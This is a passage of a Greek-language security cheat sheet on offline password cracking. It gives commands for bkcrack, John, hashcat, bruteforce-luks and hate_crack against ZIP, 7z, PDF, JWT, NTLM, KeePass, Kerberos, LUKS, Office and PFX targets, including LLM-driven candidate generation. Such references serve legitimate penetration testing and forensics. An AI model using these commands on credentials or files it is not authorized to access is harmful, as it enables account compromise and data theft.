Χρησιμοποιήστε το [`bkcrack`](https://github.com/kimci86/bkcrack) σε καταχωρίσεις **ZipCrypto** όταν γνωρίζετε τουλάχιστον 12 byte της ροής πριν από την κρυπτογράφηση, συμπεριλαμβανομένων 8 συνεχόμενων byte. Μια καταχώριση χωρίς συμπίεση αποκαλύπτει τα αρχικά byte του αρχείου ως αυτήν τη ροή. Για μια καταχώριση DEFLATE, δεν αρκεί απλώς να γνωρίζετε το αρχικό αρχείο: η επίθεση απαιτεί αντίστοιχα συμπιεσμένα byte, τα οποία εξαρτώνται από τον συμπιεστή και τις ρυθμίσεις. Το `bkcrack` ανακτά εσωτερικά κλειδιά· η ανάκτηση του αρχικού κωδικού πρόσβασης είναι προαιρετική.<sup>[[16]](#references)[[17]](#references)</sup> Δείτε τα [τεχνάσματα ZIP](../generic-methodologies-and-resources/basic-forensic-methodology/specific-software-file-type-tricks/zips-tricks.md) για δομική εξέταση ZIP.

```bash
bkcrack -L encrypted.zip  # identify ZipCrypto and Store/Deflate entries
# Stored member: known.txt contains the member's original bytes (or a known prefix).
bkcrack -C encrypted.zip -c entry.txt -p known.txt
# Deflated member: matching.zip must contain the same compressed stream.
bkcrack -C encrypted.zip -c entry.txt -P matching.zip -p entry.txt
# Replace KEY0..KEY2 with the three recovered keys; assumes entries share a password.
bkcrack -C encrypted.zip -k KEY0 KEY1 KEY2 -D decrypted.zip
```

### 7z

```bash
cat /usr/share/wordlists/rockyou.txt | 7za t backup.7z
```

```bash
#Download and install requirements for 7z2john
wget https://raw.githubusercontent.com/magnumripper/JohnTheRipper/bleeding-jumbo/run/7z2john.pl
apt-get install libcompress-raw-lzma-perl
./7z2john.pl file.7z > 7zhash.john
```

### PDF

```bash
apt-get install pdfcrack
pdfcrack encrypted.pdf -w /usr/share/wordlists/rockyou.txt
#pdf2john didn't work well, john didn't know which hash type was
# To permanently decrypt the pdf
sudo apt-get install qpdf
qpdf --password=<PASSWORD> --decrypt encrypted.pdf plaintext.pdf
```

### <span class="translation-source-anchor" id="pdf-owner-password"></span>Κωδικός πρόσβασης κατόχου PDF

Για να παραβιάσετε τον κωδικό πρόσβασης κατόχου ενός PDF, δείτε εδώ: [https://blog.didierstevens.com/2022/06/27/quickpost-cracking-pdf-owner-passwords/](https://blog.didierstevens.com/2022/06/27/quickpost-cracking-pdf-owner-passwords/)

### JWT

```bash
git clone https://github.com/Sjord/jwtcrack.git
cd jwtcrack

#Bruteforce using crackjwt.py
python crackjwt.py eyJ0eXAiOiJKV1QiLCJhbGciOiJIUzI1NiJ9.eyJkYXRhIjoie1widXNlcm5hbWVcIjpcImFkbWluXCIsXCJyb2xlXCI6XCJhZG1pblwifSJ9.8R-KVuXe66y_DXVOVgrEqZEoadjBnpZMNbLGhM8YdAc /usr/share/wordlists/rockyou.txt

#Bruteforce using john
python jwt2john.py eyJ0eXAiOiJKV1QiLCJhbGciOiJIUzI1NiJ9.eyJkYXRhIjoie1widXNlcm5hbWVcIjpcImFkbWluXCIsXCJyb2xlXCI6XCJhZG1pblwifSJ9.8R-KVuXe66y_DXVOVgrEqZEoadjBnpZMNbLGhM8YdAc > jwt.john
john jwt.john #It does not work with Kali-John
```

### <span class="translation-source-anchor" id="ntlm-cracking"></span>Παραβίαση NTLM

```bash
Format:USUARIO:ID:HASH_LM:HASH_NT:::
john --wordlist=/usr/share/wordlists/rockyou.txt --format=NT file_NTLM.hashes
hashcat -a 0 -m 1000 --username file_NTLM.hashes /usr/share/wordlists/rockyou.txt --potfile-path salida_NT.pot
```

### KeePass

```bash
sudo apt-get install -y kpcli #Install keepass tools like keepass2john
keepass2john file.kdbx > hash #The keepass is only using password
keepass2john -k <file-password> file.kdbx > hash # The keepass is also using a file as a needed credential
#The keepass can use a password and/or a file as credentials, if it is using both you need to provide them to keepass2john
john --wordlist=/usr/share/wordlists/rockyou.txt hash
```

### <span class="translation-source-anchor" id="keberoasting"></span>Επίθεση Kerberoasting

```bash
john --format=krb5tgs --wordlist=passwords_kerb.txt hashes.kerberoast
hashcat -m 13100 --force -a 0 hashes.kerberoast passwords_kerb.txt
./tgsrepcrack.py wordlist.txt 1-MSSQLSvc~sql01.medin.local~1433-MYDOMAIN.LOCAL.kirbi
```

### <span class="translation-source-anchor" id="lucks-image"></span>Εικόνα LUKS

#### <span class="translation-source-anchor" id="method-1"></span>Μέθοδος 1

Εγκατάσταση: [https://github.com/glv2/bruteforce-luks](https://github.com/glv2/bruteforce-luks)

```bash
bruteforce-luks -f ./list.txt ./backup.img
cryptsetup luksOpen backup.img mylucksopen
ls /dev/mapper/ #You should find here the image mylucksopen
mount /dev/mapper/mylucksopen /mnt
```

#### <span class="translation-source-anchor" id="method-2"></span>Μέθοδος 2

```bash
cryptsetup luksDump backup.img #Check that the payload offset is set to 4096
dd if=backup.img of=luckshash bs=512 count=4097 #Payload offset +1
hashcat -m 14600 -a 0 luckshash  wordlists/rockyou.txt
cryptsetup luksOpen backup.img mylucksopen
ls /dev/mapper/ #You should find here the image mylucksopen
mount /dev/mapper/mylucksopen /mnt
```

Ένας ακόμη οδηγός BF για LUKS: [http://blog.dclabs.com.br/2020/03/bruteforcing-linux-disk-encription-luks.html?m=1](http://blog.dclabs.com.br/2020/03/bruteforcing-linux-disk-encription-luks.html?m=1)

### MySQL

```bash
#John hash format
<USERNAME>:$mysqlna$<CHALLENGE>*<RESPONSE>
dbuser:$mysqlna$112233445566778899aabbccddeeff1122334455*73def07da6fba5dcc1b19c918dbd998e0d1f3f9d
```

### <span class="translation-source-anchor" id="pgpgpg-private-key"></span>Ιδιωτικό κλειδί PGP/GPG

```bash
gpg2john private_pgp.key #This will generate the hash and save it in a file
john --wordlist=/usr/share/wordlists/rockyou.txt ./hash
```

### Cisco

<figure><img src="../images/image (663).png" alt=""><figcaption></figcaption></figure>

### <span class="translation-source-anchor" id="dpapi-master-key"></span>Κύριο κλειδί DPAPI

Χρησιμοποιήστε [https://github.com/openwall/john/blob/bleeding-jumbo/run/DPAPImk2john.py](https://github.com/openwall/john/blob/bleeding-jumbo/run/DPAPImk2john.py) και μετά το john

### <span class="translation-source-anchor" id="open-office-pwd-protected-column"></span>Στήλη προστατευμένη με κωδικό πρόσβασης στο Open Office

Αν έχετε ένα αρχείο xlsx με μια στήλη προστατευμένη με κωδικό πρόσβασης, μπορείτε να την αποπροστατεύσετε:

- **Ανεβάστε το στο Google Drive** και ο κωδικός πρόσβασης θα αφαιρεθεί αυτόματα
- Για να το **αφαιρέσετε** **χειροκίνητα**:

```bash
unzip file.xlsx
grep -R "sheetProtection" ./*
# Find something like: <sheetProtection algorithmName="SHA-512"
hashValue="hFq32ZstMEekuneGzHEfxeBZh3hnmO9nvv8qVHV8Ux+t+39/22E3pfr8aSuXISfrRV9UVfNEzidgv+Uvf8C5Tg" saltValue="U9oZfaVCkz5jWdhs9AA8nA" spinCount="100000" sheet="1" objects="1" scenarios="1"/>
# Remove that line and rezip the file
zip -r file.xls .
```

### <span class="translation-source-anchor" id="pfx-certificates"></span>Πιστοποιητικά PFX

```bash
# From https://github.com/Ridter/p12tool
./p12tool crack -c staff.pfx -f /usr/share/wordlists/rockyou.txt
# From https://github.com/crackpkcs12/crackpkcs12
crackpkcs12 -d /usr/share/wordlists/rockyou.txt ./cert.pfx
```

## <span class="translation-source-anchor" id="tools"></span>Εργαλεία

**Παραδείγματα hash:** [https://openwall.info/wiki/john/sample-hashes](https://openwall.info/wiki/john/sample-hashes)

### <span class="translation-source-anchor" id="hash-identifier"></span>Αναγνωριστικό hash

```bash
hash-identifier
> <HASH>
```

### <span class="translation-source-anchor" id="wordlists-1"></span>Λίστες λέξεων

- **Rockyou**
- [**Probable-Wordlists**](https://github.com/berzerk0/Probable-Wordlists)
- [**Kaonashi**](https://github.com/kaonashi-passwords/Kaonashi/tree/master/wordlists)
- [**Seclists - Κωδικοί πρόσβασης**](https://github.com/danielmiessler/SecLists/tree/master/Passwords)

### <span class="translation-source-anchor" id="wordlist-generation-tools"></span>**Εργαλεία δημιουργίας λιστών λέξεων**

- [**kwprocessor**](https://github.com/hashcat/kwprocessor): Προηγμένη γεννήτρια ακολουθιών πληκτρολόγησης με διαμορφώσιμους βασικούς χαρακτήρες, διάταξη πλήκτρων και διαδρομές.

```bash
kwp64.exe basechars\custom.base keymaps\uk.keymap routes\2-to-10-max-3-direction-changes.route -o D:\Tools\keywalk.txt
```

### <span class="translation-source-anchor" id="john-mutation"></span>Μεταλλάξεις John

Διαβάστε το _**/etc/john/john.conf**_ και διαμορφώστε το

```bash
john --wordlist=words.txt --rules --stdout > w_mutated.txt
john --wordlist=words.txt --rules=all --stdout > w_mutated.txt #Apply all rules
```

### Hashcat

#### <span class="translation-source-anchor" id="hashcat-attacks"></span>Επιθέσεις Hashcat

- **Επίθεση με λίστα λέξεων** (`-a 0`) με κανόνες

Το **Hashcat** περιλαμβάνει ήδη έναν **φάκελο με κανόνες** , αλλά μπορείτε να βρείτε [**άλλους ενδιαφέροντες κανόνες εδώ**](https://github.com/kaonashi-passwords/Kaonashi/tree/master/rules).

```
hashcat.exe -a 0 -m 1000 C:\Temp\ntlm.txt .\rockyou.txt -r rules\best64.rule
```

#### <span class="translation-source-anchor" id="explain-and-profile-rule-files"></span>Επεξήγηση και ανάλυση αρχείων κανόνων

Οι κανόνες του Hashcat εκτελούν τα opcodes από αριστερά προς τα δεξιά. Αυτό διαβάζεται εύκολα λάθος όταν οι ενέργειες γίνονται στη θέση μηδέν: `^e ^h ^t` προσθέτει στην αρχή το `e`, έπειτα το `h` και στη συνέχεια το `t`, μετατρέποντας έτσι το `password` σε `thepassword`. Οι αντικαταστάσεις συγκρίνουν byte με διάκριση πεζών-κεφαλαίων, επομένως ένας κανόνας όπως ο `sa@` δεν κάνει τίποτα όταν συναντά ένα κεφαλαίο `A`. Δοκιμάστε άγνωστους κανόνες σε αντιπροσωπευτικές λέξεις βάσης με πεζά, κεφαλαία και συνδυασμό πεζών-κεφαλαίων, προτού αφιερώσετε χρόνο GPU σε αυτούς.<sup>[[6]](#references)[[9]](#references)</sup>

Το [HashcatRosetta](https://github.com/bandrel/HashcatRosetta) μπορεί να εμφανίσει κάθε ενδιάμεσο υποψήφιο και να συνοψίσει την κατανομή των opcode ενός πλήρους αρχείου κανόνων. Οι στατικές καταμετρήσεις των opcode αποκαλύπτουν αν ένα αρχείο κυρίως προσθέτει χαρακτήρες στο τέλος ή στην αρχή, αντικαθιστά χαρακτήρες ή τους περικόπτει. Δεν αποδεικνύουν ότι ένας κανόνας θα σπάσει έναν κωδικό πρόσβασης, αλλά βοηθούν στην επιλογή ενός συνόλου κανόνων που ταιριάζει στα παρατηρούμενα μοτίβα κωδικών πρόσβασης του πληθυσμού-στόχου.<sup>[[6]](#references)[[9]](#references)</sup>

```bash
uv tool install git+https://github.com/bandrel/HashcatRosetta.git
hashcat-rosetta --explain '^e ^h ^t' --baseword password
hashcat-rosetta rules.rule --analyze-rules
```

#### <span class="translation-source-anchor" id="reduce-redundant-rules-with-debug-logs"></span>Περιορίστε τους πλεονάζοντες κανόνες με αρχεία καταγραφής εντοπισμού σφαλμάτων

Η λειτουργία εντοπισμού σφαλμάτων του Hashcat καταγράφει τους μετασχηματισμούς των κανόνων ξεχωριστά από τη συνήθη έξοδο κατάστασης και αποτελεσμάτων. Η λειτουργία `4` γράφει `baseword:rule:candidate`· η λειτουργία `5` προσθέτει τη λίστα λέξεων προέλευσης. Ορίζετε πάντα ρητά το `--debug-file`. Διαφορετικά, το Hashcat ανοίγει το `hashcat.debugfile` στον κατάλογο προφίλ του, ενώ η ανακατεύθυνση της stdout καταγράφει τη ροή της κονσόλας και όχι αυτές τις εγγραφές. Τα αρχεία εντοπισμού σφαλμάτων ανοίγονται σε λειτουργία προσθήκης, γι' αυτό αφαιρέστε ή περιστρέψτε ένα παλιό αρχείο πριν από μια νέα μέτρηση και προστατέψτε το, καθώς περιέχει λέξεις βάσης και υποψήφιους κωδικούς σε απλό κείμενο.<sup>[[7]](#references)[[8]](#references)[[9]](#references)</sup>

```bash
rm -f debug.txt
hashcat -m 1000 -a 0 --debug-mode 5 --debug-file debug.txt \
  -r rules.rule hashes.txt wordlist.txt
hashcat-rosetta debug.txt --rules --metric candidates --top 25
hashcat-rosetta debug.txt --basewords --detail
hashcat-rosetta debug.txt --wordlists --detail
hashcat-rosetta debug.txt --export report.json --format json
```

Χρησιμοποιήστε το `frequency` για να εντοπίσετε τους κανόνες που εφαρμόζονται συχνότερα, το `basewords` για να μετρήσετε την κάλυψη διακριτών εισόδων και το `candidates` για να μετρήσετε τις διακριτές εξόδους. Η κατάταξη των υποψηφίων είναι συνήθως το καλύτερο σημείο εκκίνησης για τον περιορισμό των κανόνων, επειδή ένας κανόνας που εφαρμόζεται συχνά μπορεί και πάλι να καταλήγει σε διπλότυπους υποψηφίους για πολλές εισόδους. Αντιγράψτε τους κανόνες με τη μεγαλύτερη αξία σε ένα μικρότερο αρχείο, εκτελέστε το ξανά στα hashes που απομένουν και συγκρίνετε τις αναφορές μεταξύ των εκτελέσεων. Η λειτουργία `5` δείχνει επίσης αν κάθε λίστα λέξεων προέλευσης συνεισφέρει χρήσιμες λέξεις βάσης· επιβάλετε την ανάλυση με το `--debug-mode 4` ή το `--debug-mode 5` όταν οι άνω και κάτω τελείες στα δεδομένα καθιστούν αμφίσημο τον αυτόματο εντοπισμό.<sup>[[6]](#references)[[9]](#references)</sup>

- Επίθεση **συνδυασμού λιστών λέξεων**

Με το hashcat μπορείτε να **συνδυάσετε 2 λίστες λέξεων σε 1** .\
Αν η λίστα 1 περιείχε τη λέξη **"hello"** και η δεύτερη περιείχε 2 γραμμές με τις λέξεις **"world"** και **"earth"**. Θα δημιουργηθούν οι λέξεις `helloworld` και `helloearth`.

```bash
# This will combine 2 wordlists
hashcat.exe -a 1 -m 1000 C:\Temp\ntlm.txt .\wordlist1.txt .\wordlist2.txt

# Same attack as before but adding chars in the newly generated words
# In the previous example this will generate:
## hello-world!
## hello-earth!
hashcat.exe -a 1 -m 1000 C:\Temp\ntlm.txt .\wordlist1.txt .\wordlist2.txt -j $- -k $!
```

#### <span class="translation-source-anchor" id="grammar-driven-combinator-attacks-encrypted-office-example"></span>Επιθέσεις συνδυασμού βάσει γραμματικής (παράδειγμα κρυπτογραφημένου εγγράφου Office)

Ένας κωδικός πρόσβασης μπορεί να είναι μεγάλος και να περιλαμβάνει πολλές κατηγορίες χαρακτήρων, αλλά να έχει μικρό **αποτελεσματικό χώρο αναζήτησης** όταν ακολουθεί γνωστή γραμματική. Για ένα κρυπτογραφημένο έγγραφο Office που αποκτήθηκε στο πλαίσιο εξουσιοδοτημένης αξιολόγησης, το `office2john.py` εξάγει την εγγραφή επαλήθευσης κωδικού πρόσβασης· έτσι καθίσταται δυνατή η τοπική δοκιμή εικασιών, χωρίς κλειδώματα, περιορισμούς ρυθμού ή MFA σε σύνδεση. Δεν παρακάμπτει την κρυπτογράφηση του εγγράφου.<sup>[[2]](#references)[[5]](#references)</sup>

Αφαιρέστε το πεδίο ονόματος αρχείου που προσθέτει στην αρχή το John, ώστε το Hashcat να λάβει μόνο την εγγραφή επαλήθευσης:<sup>[[2]](#references)</sup>

```bash
python3 /path/to/office2john.py secrets.xlsx | sed 's/^[^:]*://' > office.hash
head -c 40 office.hash; echo
```

Επιλέξτε το `-m` από το εξαγόμενο πρόθεμα και όχι από την επέκταση αρχείου. Το Hashcat αντιστοιχίζει τα `$office$*2007*`, `$office$*2010*` και `$office$*2013*` στις λειτουργίες `9400`, `9500` και `9600`· Οι παλαιότερες εγγραφές `$oldoffice$0/$1` και `$oldoffice$3/$4` χρησιμοποιούν τις λειτουργίες `9700` και `9800`, αντίστοιχα.<sup>[[3]](#references)</sup>

Αν πληροφορίες από επαναχρησιμοποίηση κωδικών πρόσβασης, πολιτικές, υποδείξεις ή άτομα που γνωρίζουν τον χρήστη αποκαλύπτουν μια γραμματική όπως η `<word><number><optional !><word>`, δημιουργήστε από αυτήν το πρόθεμα που μπορεί να απαριθμηθεί ανεξάρτητα, ως αριστερό λεξικό. Αυτό το παράδειγμα δοκιμάζει αριθμούς από `0` έως `99`· αντικαταστήστε το εύρος και τους μετασχηματισμούς με στοιχεία από την αξιολόγηση.<sup>[[5]](#references)</sup>

```bash
while IFS= read -r word; do
  for number in $(seq 0 99); do
    printf '%s%s\n%s%s!\n' "$word" "$number" "$word" "$number"
  done
done < words.txt > wordsAndNumbers.txt
```

Η λειτουργία επίθεσης `1` του Hashcat προσθέτει κάθε γραμμή του δεξιού λεξικού σε κάθε γραμμή του αριστερού λεξικού, οπότε αρχεία με `L` και `R` γραμμές παράγουν `L × R` υποψήφιους κωδικούς πριν από την εφαρμογή οποιωνδήποτε κανόνων. Η ακόλουθη εντολή αφορά ειδικά μια παλαιότερη εγγραφή `$oldoffice$3/$4`· αλλάξτε τη λειτουργία για άλλες μορφές Office.<sup>[[3]](#references)[[4]](#references)[[5]](#references)</sup>

```bash
hashcat -m 9800 -a 1 office.hash wordsAndNumbers.txt english-88k-upper.txt
```

Αυτό το μοτίβο προεπεξεργασίας εφαρμόζεται και σε άλλες μορφές που μπορούν να επαληθευτούν εκτός σύνδεσης: απαριθμήστε μόνο εύλογες παραλλαγές κεφαλαίων, ημερομηνιών, διαχωριστικών, ψηφίων ή σημείων στίξης για ένα στοιχείο και, στη συνέχεια, συνδυάστε το με το υπόλοιπο στοιχείο αντί να δοκιμάζετε εξαντλητικά ολόκληρο το ονομαστικό μήκος.<sup>[[4]](#references)[[5]](#references)</sup>

- **Επίθεση με μάσκα** (`-a 3`)

```bash
# Mask attack with simple mask
hashcat.exe -a 3 -m 1000 C:\Temp\ntlm.txt ?u?l?l?l?l?l?l?l?d

hashcat --help #will show the charsets and are as follows
? | Charset
===+=========
l | abcdefghijklmnopqrstuvwxyz
u | ABCDEFGHIJKLMNOPQRSTUVWXYZ
d | 0123456789
h | 0123456789abcdef
H | 0123456789ABCDEF
s | !"#$%&'()*+,-./:;<=>?@[\]^_`{|}~
a | ?l?u?d?s
b | 0x00 - 0xff

# Mask attack declaring custom charset
hashcat.exe -a 3 -m 1000 C:\Temp\ntlm.txt -1 ?d?s ?u?l?l?l?l?l?l?l?1
## -1 ?d?s defines a custom charset (digits and specials).
## ?u?l?l?l?l?l?l?l?1 is the mask, where "?1" is the custom charset.

# Mask attack with variable password length
## Create a file called masks.hcmask with this content:
?d?s,?u?l?l?l?l?1
?d?s,?u?l?l?l?l?l?1
?d?s,?u?l?l?l?l?l?l?1
?d?s,?u?l?l?l?l?l?l?l?1
?d?s,?u?l?l?l?l?l?l?l?l?1
## Use it to crack the password
hashcat.exe -a 3 -m 1000 C:\Temp\ntlm.txt .\masks.hcmask
```

#### <span class="translation-source-anchor" id="validate-hcmask-files-before-a-run"></span>Επικυρώστε τα αρχεία `.hcmask` πριν από την εκτέλεση

Μια κακοσχηματισμένη γραμμή μπορεί να περάσει απαρατήρητη ανάμεσα σε έγκυρες μάσκες, επομένως επικυρώστε ολόκληρο το αρχείο και τον εκτιμώμενο χώρο κλειδιών του πριν ξεκινήσετε την επίθεση. Το HashcatRosetta αναφέρει τη γραμμή που προκαλεί το σφάλμα και επιστρέφει μη μηδενικό κωδικό κατάστασης όταν οποιαδήποτε μάσκα δεν είναι έγκυρη, καθιστώντας τον έλεγχο κατάλληλο για σκριπτ ή CI.<sup>[[6]](#references)[[9]](#references)</sup>

```bash
hashcat-rosetta masks.hcmask --verify-masks
```

Μην κανονικοποιείτε αρχεία μάσκας με γενικά προγράμματα ανάλυσης CSV ή κειμένου. Το Hashcat υποστηρίζει προσαρμοσμένα σύνολα χαρακτήρων από `?1` έως `?8`, αντιμετωπίζει το `#` ως σχόλιο μόνο όταν είναι το πρώτο byte και αφαιρεί τις διαφυγές ανάστροφης καθέτου σε ένα πέρασμα πριν ερμηνεύσει τα διακριτικά `?`. Επομένως, τα αρχικά κενά πριν από το `#` αποτελούν δεδομένα μάσκας, ενώ η διαφυγή μπορεί να αλλάξει το αν μια ακολουθία είναι κυριολεκτικό κείμενο ή διακριτικό συνόλου χαρακτήρων.<sup>[[6]](#references)[[9]](#references)</sup>

- Επίθεση με λεξικό + μάσκα (`-a 6`) / μάσκα + λεξικό (`-a 7`)

```bash
# Mask numbers will be appended to each word in the wordlist
hashcat.exe -a 6 -m 1000 C:\Temp\ntlm.txt \wordlist.txt ?d?d?d?d

# Mask numbers will be prepended to each word in the wordlist
hashcat.exe -a 7 -m 1000 C:\Temp\ntlm.txt ?d?d?d?d \wordlist.txt
```

#### <span class="translation-source-anchor" id="target-trained-hashcat-passes-with-hate_crack"></span>Περάσματα Hashcat προσαρμοσμένα στον στόχο με το hate_crack

Το [hate_crack](https://github.com/trustedsec/hate_crack) ενορχηστρώνει τοπικά περάσματα Hashcat αφού έχετε ένα αρχείο κατακερματισμών και γνωρίζετε τη λειτουργία Hashcat που αντιστοιχεί σε αυτό. Το ίδιο το Hashcat πρέπει να εγκατασταθεί ξεχωριστά. Κλωνοποιήστε το αποθετήριο μαζί με τα submodules, εκτελέστε το `make` και, στη συνέχεια, ξεκινήστε μια διαδραστική συνεδρία· η ενδεικτική λειτουργία `1000` είναι για NTLM, όχι μια καθολική προεπιλογή. Οι υπάρχοντες κλώνοι χρειάζονται την εντολή `git submodule update --init --recursive` πριν από τη χρήση των επιλογών PCFG και PRINCE-LING.<sup>[[13]](#references)[[14]](#references)</sup>

```bash
git clone --recurse-submodules https://github.com/trustedsec/hate_crack.git
cd hate_crack
make
hate_crack hashes.txt 1000
```

**Μάθετε μια γραμματική από ανακτημένα απλά κείμενα.** Εκτελέστε αρχικά ένα πέρασμα λεξικού/κανόνων και, στη συνέχεια, εκπαιδεύστε το `pcfg_cracker` με απλά κείμενα σχετικά με τον στόχο. Ορίστε το `pcfgRuleset` στο `config.json` στο εκπαιδευμένο σύνολο κανόνων και επιλέξτε PCFG (μενού `20`) για να τροφοδοτήσετε το Hashcat με πιθανές δομές ή PRINCE-LING (`21`) για να δημιουργήσετε μια βασική λίστα PRINCE καθοδηγούμενη από γραμματική. Οριοθετήστε τις δύο γεννήτριες με τα `pcfgMaxCandidates` και `pcfgPrinceLingMaxCandidates`· το hate_crack δεν εκπαιδεύει τη γραμματική για εσάς. Το PCFG μαθαίνει την πιθανότητα δομών, όπως βασική λέξη συν ψηφία και σύμβολα, σε αντίθεση με τη σταθερή γραμματική στο [παράδειγμα συνδυασμού](#grammar-driven-combinator-attacks-encrypted-office-example).<sup>[[10]](#references)[[13]](#references)[[14]](#references)</sup>

```bash
cd pcfg_cracker
python3 trainer.py -t ../target-plaintexts.txt -r TARGET
cd ..
# Set pcfgRuleset to TARGET in config.json, then select 20 or 21.
hate_crack hashes.txt 1000
```

**Το Mine αντλεί κανόνες από γνωστούς κωδικούς πρόσβασης.** Το Spoonman (μενού `22`) παίρνει ένα σώμα κειμένου απλού κειμένου, συμπεριλαμβανομένου του μη κενoύ αρχείου `.out` της τρέχουσας συνεδρίας, και παράγει πεζά βασικά λεκτικά μαζί με κανόνες Hashcat που ανασυνθέτουν τους κωδικούς πρόσβασης που παρατηρήθηκαν. Κατατάσσει τους κανόνες με βάση τον αριθμό των κωδικών πρόσβασης του σώματος κειμένου που αναπαράγουν. Ξεκινήστε από το επίπεδο κάλυψης 50% και επεκτείνετε μόνο αν δικαιολογείται ο πρόσθετος χώρος κλειδιών· συνδυάστε τα βασικά λεκτικά που προέκυψαν με άλλες σχετικές λίστες λέξεων, όταν η κάλυψη περιορίζεται από τη λέξη-κορμό που λείπει και όχι από τη μετάλλαξη. Το Hashcat δέχεται το πολύ 31 συναρτήσεις ανά κανόνα, ενώ το αλφάβητο θέσεων απευθύνεται μόνο στους δείκτες `0`–`35`· το Spoonman χρησιμοποιεί ένα βασικό λεκτικό αυτούσιο και έναν κανόνα χωρίς ενέργεια όταν δεν είναι δυνατή η κωδικοποίηση ενός κωδικού πρόσβασης. Τα πολύ μεγάλα σώματα κειμένου μπορεί να φτάσουν το όριο του μετρητή με περιορισμένη μνήμη, γι' αυτό εξετάστε την αναφερόμενη κάλυψη αντί να θεωρείτε δεδομένη την πλήρη ανασύνθεση. Δείτε τη [συμπεριφορά κανόνων του Hashcat](#explain-and-profile-rule-files) πριν επαναχρησιμοποιήσετε ανεξάρτητα την έξοδο.<sup>[[12]](#references)[[13]](#references)[[14]](#references)</sup>

**Επιλέξτε γεννήτρια ανάλογα με τα διαθέσιμα στοιχεία.** Το OMEN (`13`) εκπαιδεύει ένα μοντέλο μεταβάσεων χαρακτήρων από μια λίστα κωδικών πρόσβασης και απαριθμεί υποψήφιους κωδικούς με σειρά πιθανότητας, με ανώτατο όριο το `omenMaxCandidates`. Η ωμή βία Markov (`15`) μπορεί αντί γι' αυτό να δημιουργήσει έναν πίνακα `.hcstat2` από τα σπασμένα hashes του τρέχοντος `.out` ή από μια επιλεγμένη λίστα και να δοκιμάσει ένα εύρος αυξανόμενων μηκών. Όταν οι πληροφορίες για τον στόχο είναι πεζό κείμενο και όχι κωδικοί πρόσβασης, το N-gram (`16`) τροφοδοτεί ένα σώμα κειμένου, συμπεριλαμβανομένων αρχείων gzip, στο `ngramX.bin`· το προεπιλεγμένο μέγεθος ομάδας είναι τρία. Πρόκειται για εναλλακτικές, όχι για τρία αντίγραφα της ίδιας λίστας υποψήφιων κωδικών.<sup>[[11]](#references)[[13]](#references)[[14]](#references)</sup>

**Επεκτείνετε μόνο μικρά και εύλογα σύνολα.** Το Permutation (`17`) αναδιατάσσει όλους τους χαρακτήρες κάθε λέξης εισόδου, οπότε ακόμη και μία λέξη οκτώ χαρακτήρων δίνει `8!` διατάξεις. Το Combipow (`19`) παράγει μη κενές συνδυαστικές υποομάδες από ένα μικρό σύνολο λέξεων φράσης πρόσβασης· το `-s` εισάγει κενά και το εργαλείο απορρίπτει περισσότερες από 63 γραμμές εισόδου. Το Combinator (`6`) μπορεί να συνενώσει πολλές λίστες λέξεων με διαχωριστικά μέσω του `--sepFill`· η συνηθισμένη συνένωση δύο λιστών καλύπτεται από τον παραπάνω [εγγενή συνδυαστή του Hashcat](#hashcat-attacks).<sup>[[13]](#references)[[14]](#references)</sup>

**Ορίστε όρια στις επιθέσεις με βάση την ανατροφοδότηση.** Το Fingerprint (`5`) επεκτείνει επαναληπτικά τους νεοανακτημένους κωδικούς πρόσβασης, αυξάνοντας το μήκος των τμημάτων, αντί να επεκτείνει ξανά όλο το σώμα κειμένου σε κάθε γύρο· το όριο χώρου κλειδιών συνδυασμών παραλείπει μια υπερβολικά μεγάλη εκτέλεση `-a 1`. Το Hybrid (`7`) δοκιμάζει πρώτα φθηνότερες διακοσμήσεις `?s?d` και έπειτα ευρύτερες μάσκες προσθήκης στην αρχή ή στο τέλος `?a`, ενώ το `hcatHybridMaxRuntime` περιορίζει τη διάρκεια εκτέλεσης. Αυτό έχει σημασία επειδή το κόστος μιας υβριδικής εκτέλεσης είναι το μέγεθος της λίστας λέξεων επί τον χώρο της μάσκας, οπότε μια ευρεία μάσκα σε μεγάλη λίστα μπορεί να ξεπεράσει κατά πολύ τις αρχικές εκτελέσεις.<sup>[[13]](#references)[[14]](#references)</sup>

**Δημιουργήστε υποψήφιους κωδικούς από ανακτημένους κωδικούς πρόσβασης με ένα τοπικό LLM.** Αφού μια αρχική εκτέλεση παράγει ένα μη κενό `<hashfile>.out`, η επίθεση LLM του hate_crack (κύριο μενού `12`, υπομενού **Σπασμένοι κωδικοί πρόσβασης** `3`) μπορεί να συναγάγει βασικά λεκτικά, χρόνια, επιθήματα και χρήση κεφαλαίων/πεζών ανάλογα με τον στόχο και έπειτα να υποβάλει νέους υποψήφιους κωδικούς στο Hashcat. Σε μικρά σώματα κειμένου, τα ανακτημένα κείμενα απλού κειμένου μπορούν να συμπεριληφθούν στην προτροπή του μοντέλου· τα μεγαλύτερα σώματα συνοψίζονται σε στατιστικά στοιχεία. Έτσι γενικεύονται τα μοτίβα που παρατηρήθηκαν, αντί να αναπαράγονται απλώς οι προκαθορισμένοι [κανόνες](#explain-and-profile-rule-files) ή οι [μάσκες](#hashcat-attacks) παραπάνω.<sup>[[13]](#references)[[14]](#references)</sup>

Διαμορφώστε ένα ήδη διαθέσιμο τοπικό μοντέλο Ollama στο `.env` του hate_crack· το μοντέλο δεν λαμβάνεται αυτόματα. Η ρύθμιση `OLLAMA_NO_CLOUD=true` απορρίπτει μοντέλα με ετικέτα cloud και διευθύνσεις απομακρυσμένων τελικών σημείων. Ένα τελικό σημείο localhost από μόνο του δεν αρκεί: το Ollama μπορεί να προωθήσει απομακρυσμένα ένα μοντέλο `-cloud`, ενώ οι προτροπές μπορεί να περιέχουν ανακτημένα κείμενα απλού κειμένου ή στατιστικά στοιχεία του σώματος κειμένου. Αυτή η ρύθμιση εξακολουθεί να επιτρέπει τελικά σημεία ιδιωτικού δικτύου και δεν μπορεί να αποκλείσει έναν διαμεσολαβητή μεταφοράς, οπότε επαληθεύστε τη διαδρομή εξαγωγής συμπερασμάτων προτού στείλετε δεδομένα πελατών.<sup>[[13]](#references)[[14]](#references)[[15]](#references)</sup>

```dotenv
LLM_BACKEND=ollama
OLLAMA_HOST=localhost:11434
OLLAMA_MODEL=qwen3:4b-instruct
OLLAMA_NO_CLOUD=true
```

```bash
hate_crack hashes.txt 1000
# Select 12 (LLM Attack), then 3 (Cracked passwords).
```

